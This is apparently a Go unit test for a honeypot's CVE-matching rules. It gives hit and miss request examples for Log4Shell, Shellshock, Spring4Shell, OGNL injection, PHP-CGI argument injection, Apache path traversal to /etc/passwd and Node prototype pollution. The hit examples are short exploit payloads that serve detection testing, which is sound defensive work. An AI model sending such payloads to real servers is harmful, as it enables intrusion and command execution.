package cvematch

import (
	"testing"
)

// Required portal / sensor base rules that must each have ≥1 hit and ≥1 miss
// against NewBase(). Sources: website threat_rules_corpus.json /
// cve_rule_vectors.json at commit 10182690, plus node2shell.go markers.
var requiredBaseRuleExamples = []struct {
	id     string
	source string
	hit    Event
	miss   Event
}{
	{
		id:     "log4shell",
		source: "website tests/fixtures/threat_rules_corpus.json (log4shell header)",
		hit:    Event{Method: "GET", Path: "/", Headers: map[string]string{"X-Api-Version": "${jndi:ldap://x.y/a}"}},
		miss:   Event{Method: "GET", Path: "/", Headers: map[string]string{"User-Agent": "Mozilla/5.0"}},
	},
	{
		id:     "shellshock",
		source: "website tests/fixtures/threat_rules_corpus.json (shellshock)",
		hit:    Event{Method: "GET", Path: "/cgi-bin/test", Headers: map[string]string{"User-Agent": "() { :; }; /bin/bash -c id"}},
		miss:   Event{Method: "GET", Path: "/", Headers: map[string]string{"User-Agent": "Mozilla/5.0"}},
	},
	{
		id:     "spring4shell",
		source: "website tests/fixtures/threat_rules_corpus.json (spring4shell-hit-extra-0)",
		hit:    Event{Method: "POST", Path: "/", Body: "class.module.classLoader.resources"},
		miss:   Event{Method: "GET", Path: "/classloader"},
	},
	{
		id:     "confluence-ognl",
		source: "website tests/fixtures/threat_rules_corpus.json (confluence-ognl-hit-extra-0)",
		hit:    Event{Method: "GET", Path: "/${@java.lang.Runtime}"},
		miss:   Event{Method: "GET", Path: "/confluence"},
	},
	{
		id:     "struts-ognl",
		source: "website tests/fixtures/threat_rules_corpus.json (struts-ognl-hit-extra-0)",
		hit:    Event{Method: "GET", Path: "/", Headers: map[string]string{"Content-Type": "%{#context}"}},
		miss:   Event{Method: "GET", Path: "/", Headers: map[string]string{"Content-Type": "application/json"}},
	},
	{
		id:     "php-cgi-arg",
		source: "website tests/fixtures/threat_rules_corpus.json (php-cgi)",
		hit:    Event{Method: "GET", Path: "/php-cgi/php-cgi.exe", Query: "%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"},
		miss:   Event{Method: "GET", Path: "/index.php", Query: "allow_url_include=1"},
	},
	{
		id:     "spring-gateway",
		source: "website tests/fixtures/threat_rules_corpus.json (spring-gateway-hit-extra-0)",
		hit:    Event{Method: "GET", Path: "/api/actuator/gateway/routes"},
		miss:   Event{Method: "GET", Path: "/actuator/health"},
	},
	{
		id:     "apache-traversal-41773",
		source: "website tests/fixtures/cve_rule_vectors.json examples",
		hit:    Event{Method: "GET", Path: "/cgi-bin/.%2e/.%2e/etc/passwd"},
		miss:   Event{Method: "GET", Path: "/cgi-bin/status"},
	},
	{
		id:     "node2shell-proto",
		source: "honeypot internal/httpserv/node2shell.go proto markers",
		hit:    Event{Method: "POST", Path: "/", Body: "constructor[prototype][a]=1"},
		miss:   Event{Method: "GET", Path: "/", Body: "hello"},
	},
	{
		id:     "node2shell-rsc",
		source: "honeypot internal/httpserv/node2shell.go RSC markers",
		hit:    Event{Method: "POST", Path: "/", Body: `{"then":"$1:__x"}`},
		miss:   Event{Method: "GET", Path: "/", Body: "plain"},
	},
}

func TestBaseRulesPortalCoverage(t *testing.T) {
	m := NewBase()
	if err := BasePackErr(); err != nil {
		t.Fatal(err)
	}
	present := map[string]bool{}
	for _, r := range BasePack().Rules {
		present[r.ID] = true
	}

	covered := map[string]bool{}
	for _, ex := range requiredBaseRuleExamples {
		covered[ex.id] = true
		if !present[ex.id] {
			t.Errorf("FAIL base rule %q missing from BasePack (source %s)", ex.id, ex.source)
			continue
		}
		hit := m.Match(ex.hit, SensorCaps)
		if !hitHas(hit, ex.id) {
			t.Errorf("FAIL %s hit miss (source %s); hits=%v errors=%v", ex.id, ex.source, hitIDs(hit), hit.Errors)
		}
		miss := m.Match(ex.miss, SensorCaps)
		if hitHas(miss, ex.id) {
			t.Errorf("FAIL %s unexpected hit on miss example (source %s); hits=%v", ex.id, ex.source, hitIDs(miss))
		}
	}

	// Every required id must appear in the table; missing example → FAIL.
	required := []string{
		"log4shell", "shellshock", "spring4shell", "confluence-ognl", "struts-ognl",
		"php-cgi-arg", "spring-gateway", "apache-traversal-41773", "node2shell-proto", "node2shell-rsc",
	}
	for _, id := range required {
		if !covered[id] {
			t.Errorf("FAIL base rule %q has no hit/miss example in test table", id)
		}
	}
}
